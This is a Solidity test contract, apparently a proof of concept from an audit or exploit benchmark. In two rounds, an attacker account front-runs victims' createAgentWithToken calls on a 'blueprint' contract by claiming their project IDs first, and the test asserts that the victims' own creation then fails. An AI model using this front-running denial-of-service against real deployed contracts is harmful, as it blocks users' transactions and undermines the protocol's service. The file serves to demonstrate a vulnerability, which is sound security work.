// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_295_L11b1_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant USER1 = address(0x1111);
    address constant USER2 = address(0x2222);
    address constant USER3 = address(0x3333);
    address constant USER4 = address(0x4444);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        _attacker(ATTACKER);
        _victim(USER1);
        _victim(USER2);
        _victim(USER3);
        _victim(USER4);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Round 1: attacker claims pid2, blocking USER2's fresh creation
        _round("agentCreate1", keccak256("pid1"), USER1, keccak256("pid2"), USER2);

        // Round 2: repeat the attack with fresh accounts/projectIds
        _round("agentCreate2", keccak256("pid3"), USER3, keccak256("pid4"), USER4);
    }

    function _round(string memory label, bytes32 probePid, address probeUser, bytes32 attackPid, address victim)
        private
    {
        vm.prank(probeUser);
        bool okBefore = _probe(label, address(blueprint), _data(probePid));
        assertTrue(okBefore, "before probe failed");

        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            attackPid, "test base64 proposal", workerAddress, "app.crestal.network", address(mockToken)
        );

        vm.prank(victim);
        bool okAfter = _probe(label, address(blueprint), _data(attackPid));
        assertFalse(okAfter, "after probe succeeded");
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "test base64 proposal",
            workerAddress,
            "app.crestal.network",
            address(mockToken)
        );
    }
}

